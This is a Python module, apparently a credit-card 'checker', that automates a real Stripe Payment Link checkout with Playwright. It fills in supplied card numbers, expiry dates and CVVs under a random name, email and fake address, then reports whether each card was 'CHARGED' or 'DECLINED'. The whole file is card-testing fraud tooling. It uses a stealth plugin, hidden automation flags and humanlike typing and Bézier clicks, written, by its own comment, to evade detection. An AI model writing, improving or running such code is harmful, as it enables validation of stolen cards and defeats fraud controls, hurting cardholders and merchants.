"""
Altweby — Checker
Flujo para Stripe Payment Link (buy.stripe.com) de ALTWEB LLC FZ.

  Paso único:
    - Navegar a la URL del Payment Link
    - Llenar email (human_type)
    - Seleccionar país
    - Llenar dirección de facturación (human_type)
    - Llenar datos de tarjeta en iframes Stripe (human_type)
    - Llenar nombre del titular (human_type)
    - Clic en Pay (human_click con Bézier)
    - Analizar respuesta

  Screenshots de debug:
    /tmp/aw_1_cargada.png        — página cargada
    /tmp/aw_2_datos_basicos.png  — email y nombre listos
    /tmp/aw_3_direccion.png      — dirección completada
    /tmp/aw_4_tarjeta_llena.png  — campos de tarjeta llenos
    /tmp/aw_5_resultado.png      — después del clic en Pagar
    /tmp/aw_ERROR_boton.png      — si no se encuentra el botón Pay
    /tmp/aw_ERROR_general.png    — si hay excepción general
"""
import time
import random
import asyncio
from playwright.async_api import async_playwright, TimeoutError as PWTimeout
from playwright_stealth import Stealth

from .config import (
    STRIPE_PAYMENT_LINK,
    TIMEOUT_PAGE_LOAD, TIMEOUT_EMAIL_FIELD, TIMEOUT_CARD_IFRAME,
    TIMEOUT_PAY_BTN, WAIT_AFTER_LOAD, WAIT_AFTER_FILL, WAIT_AFTER_SUBMIT,
    BROWSER_HEADLESS, BROWSER_USER_AGENT, BROWSER_LOCALE, BROWSER_VIEWPORT,
    SEL_EMAIL, SEL_CARDHOLDER,
    SEL_ADDRESS_LINE1, SEL_ADDRESS_CITY, SEL_ADDRESS_STATE,
    SEL_ADDRESS_ZIP, SEL_ADDRESS_COUNTRY,
    SEL_PAY_BTN,
    SEL_CARD_NUMBER, SEL_EXPIRY, SEL_CVC,
)
from .helpers import (
    random_email, random_name, format_month, format_year,
    expiry_for_form, get_fake_address,
    human_click, human_type,
)
from .response_parser import parse_result


async def _try_select(page, selectors: list, value: str = None, label: str = None) -> bool:
    """Intenta seleccionar en un dropdown."""
    for sel in selectors:
        try:
            el = await page.query_selector(sel)
            if el:
                if label:
                    await el.select_option(label=label)
                elif value:
                    await el.select_option(value=value)
                return True
        except Exception:
            continue
    return False


async def _fill_card_in_iframes(page, ccn: str, expiry: str, cvv: str) -> bool:
    """
    Busca los iframes de Stripe Elements y llena los campos de tarjeta
    usando force=True + human_type para evadir detección y overlays.
    """
    card_filled = False
    expiry_filled = False
    cvc_filled = False

    for frame in page.frames:
        url = frame.url or ""
        if "stripe" not in url:
            continue
        try:
            card_el = await frame.query_selector(", ".join(SEL_CARD_NUMBER))
            if card_el:
                await card_el.click(force=True, timeout=3000)
                await human_type(card_el, ccn)
                card_filled = True
                await asyncio.sleep(0.5)

                exp_el = await frame.query_selector(", ".join(SEL_EXPIRY))
                if exp_el:
                    await exp_el.click(force=True, timeout=3000)
                    await human_type(exp_el, expiry.replace("/", ""))
                    expiry_filled = True
                await asyncio.sleep(0.5)

                cvc_el = await frame.query_selector(", ".join(SEL_CVC))
                if cvc_el:
                    await cvc_el.click(force=True, timeout=3000)
                    await human_type(cvc_el, cvv)
                    cvc_filled = True
                return True

        except Exception:
            continue

    return card_filled or expiry_filled or cvc_filled


async def altweby_check(ccn: str, mes: str, anio: str, cvv: str,
                        country_name: str = "United States") -> dict:
    """
    Punto de entrada del checker Altweby.

    Parámetros:
        ccn          : número de tarjeta
        mes          : mes  ("03" o "3")
        anio         : año  ("2030" o "30")
        cvv          : código de seguridad
        country_name : país del BIN (para datos de dirección)

    Retorna:
        {"status": "CHARGED"|"DECLINED"|"ERROR", "response": str, "took": int}
    """
    inicio = time.time()
    result = {"status": "DECLINED", "response": "Unknown error", "took": 0}

    email  = random_email()
    nombre = random_name()
    mes    = format_month(mes)
    anio   = format_year(anio)
    expiry = expiry_for_form(mes, anio)
    addr   = get_fake_address(country_name)

    async with Stealth().use_async(async_playwright()) as p:
        browser = await p.chromium.launch(
            headless=BROWSER_HEADLESS,
            args=[
                "--disable-blink-features=AutomationControlled",
                "--no-sandbox",
                "--disable-dev-shm-usage",
            ],
        )
        ctx = await browser.new_context(
            user_agent=BROWSER_USER_AGENT,
            locale=BROWSER_LOCALE,
            viewport=BROWSER_VIEWPORT,
        )
        page = await ctx.new_page()

        try:
            # ── 👁️ OJO 1: Cargar la página ────────────────────────────────
            await page.goto(
                STRIPE_PAYMENT_LINK,
                wait_until="domcontentloaded",
                timeout=TIMEOUT_PAGE_LOAD,
            )
            await page.wait_for_timeout(WAIT_AFTER_LOAD)
            await page.screenshot(path="/tmp/aw_1_cargada.png")

            # ── 1. Email ───────────────────────────────────────────────────
            try:
                await page.wait_for_selector(
                    ", ".join(SEL_EMAIL), timeout=TIMEOUT_EMAIL_FIELD
                )
            except PWTimeout:
                try:
                    await page.screenshot(path="/tmp/aw_ERROR_general.png", full_page=True)
                except Exception:
                    pass
                result["response"] = "Email field not found"
                result["took"] = round(time.time() - inicio)
                return result

            email_el = await page.query_selector(", ".join(SEL_EMAIL))
            if email_el:
                await human_type(email_el, email)
            await asyncio.sleep(1)

            # ── 2. Nombre del titular ──────────────────────────────────────
            name_el = await page.query_selector(", ".join(SEL_CARDHOLDER))
            if name_el:
                await human_type(name_el, nombre)
            await asyncio.sleep(1)
            await page.screenshot(path="/tmp/aw_2_datos_basicos.png")

            # ── 3. País y Dirección ────────────────────────────────────────
            # Seleccionar país primero para que aparezcan los campos de dirección
            try:
                country_ok = await _try_select(
                    page, SEL_ADDRESS_COUNTRY,
                    value=addr.get("country", "US"),
                    label=country_name,
                )
                if country_ok:
                    await asyncio.sleep(1.5)  # Esperar que carguen los campos
            except Exception:
                pass

            addr_el = await page.query_selector(", ".join(SEL_ADDRESS_LINE1))
            if addr_el:
                await human_type(addr_el, addr["address"])

            city_el = await page.query_selector(", ".join(SEL_ADDRESS_CITY))
            if city_el:
                await human_type(city_el, addr["city"])

            zip_el = await page.query_selector(", ".join(SEL_ADDRESS_ZIP))
            if zip_el:
                await human_type(zip_el, addr["zip"])

            # Estado: puede ser input o select
            state_el = await page.query_selector(", ".join(SEL_ADDRESS_STATE))
            if state_el:
                tag = await state_el.evaluate("el => el.tagName.toLowerCase()")
                if tag == "select":
                    try:
                        await state_el.select_option(label=addr["state"])
                    except Exception:
                        pass
                else:
                    await human_type(state_el, addr["state"])

            await asyncio.sleep(1)
            await page.screenshot(path="/tmp/aw_3_direccion.png")

            # ── 4. Campos de tarjeta (iframes Stripe) ─────────────────────
            # Esperar a que carguen los iframes
            await page.wait_for_timeout(2_000)
            stripe_frame_found = False
            for _ in range(10):
                for frame in page.frames:
                    if "stripe" in (frame.url or ""):
                        stripe_frame_found = True
                        break
                if stripe_frame_found:
                    break
                await page.wait_for_timeout(1_000)

            card_ok = await _fill_card_in_iframes(page, ccn, expiry, cvv)
            if not card_ok:
                # Fallback: intentar directamente en la página
                ccn_el = await page.query_selector(", ".join(SEL_CARD_NUMBER))
                if ccn_el:
                    await human_type(ccn_el, ccn)
                exp_el = await page.query_selector(", ".join(SEL_EXPIRY))
                if exp_el:
                    await human_type(exp_el, expiry.replace("/", ""))
                cvc_el = await page.query_selector(", ".join(SEL_CVC))
                if cvc_el:
                    await human_type(cvc_el, cvv)

            await page.wait_for_timeout(WAIT_AFTER_FILL)
            await page.screenshot(path="/tmp/aw_4_tarjeta_llena.png")

            # ── 5. Clic en Pay (manos humanas con Bézier + fallback directo) ─
            pay_selector = 'button:has-text("Pagar"), button:has-text("Pay"), .SubmitButton'
            clicked = await human_click(page, pay_selector)

            if not clicked:
                # Fallback: esperar a que el botón esté habilitado y hacer clic directo
                try:
                    await page.wait_for_selector(
                        pay_selector + ', button[data-testid="hosted-payment-submit-button"]',
                        state="visible",
                        timeout=TIMEOUT_PAY_BTN,
                    )
                    pay_btn = await page.query_selector(
                        pay_selector + ', button[data-testid="hosted-payment-submit-button"]'
                    )
                    if pay_btn:
                        await pay_btn.scroll_into_view_if_needed()
                        await asyncio.sleep(random.uniform(0.5, 1.0))
                        await pay_btn.click()
                        clicked = True
                except Exception:
                    pass

            if not clicked:
                try:
                    await page.screenshot(path="/tmp/aw_ERROR_boton.png", full_page=True)
                except Exception:
                    pass
                result["response"] = "Pay button not found or disabled"
                result["took"] = round(time.time() - inicio)
                return result

            # ── 6. Esperar respuesta de Stripe ─────────────────────────────
            # Esperamos 5s — suficiente para que aparezca el 3DS o el éxito
            await page.wait_for_timeout(5_000)

            # 📸 Captura SIEMPRE antes de parsear (así existe aunque sea 3DS)
            await page.screenshot(path="/tmp/aw_5_resultado.png", full_page=True)

            content   = await page.content()
            final_url = page.url
            result.update(parse_result(content, final_url))

            # Si en 5s no hay respuesta clara, esperar el resto y capturar de nuevo
            if result["status"] == "DECLINED" and result["response"] == "Unknown response / Timeout":
                await page.wait_for_timeout(WAIT_AFTER_SUBMIT - 5_000)
                await page.screenshot(path="/tmp/aw_5_resultado.png", full_page=True)
                content   = await page.content()
                final_url = page.url
                result.update(parse_result(content, final_url))

        except Exception as e:
            result["status"] = "ERROR"
            err_msg = str(e)
            if "Call log:" in err_msg:
                err_msg = err_msg.split("Call log:")[0].strip()
            if "===========" in err_msg:
                err_msg = err_msg.split("===========")[0].strip()
            result["response"] = err_msg[:120]
            try:
                await page.screenshot(path="/tmp/aw_ERROR_general.png", full_page=True)
            except Exception:
                pass
        finally:
            await browser.close()

    result["took"] = round(time.time() - inicio)
    return result
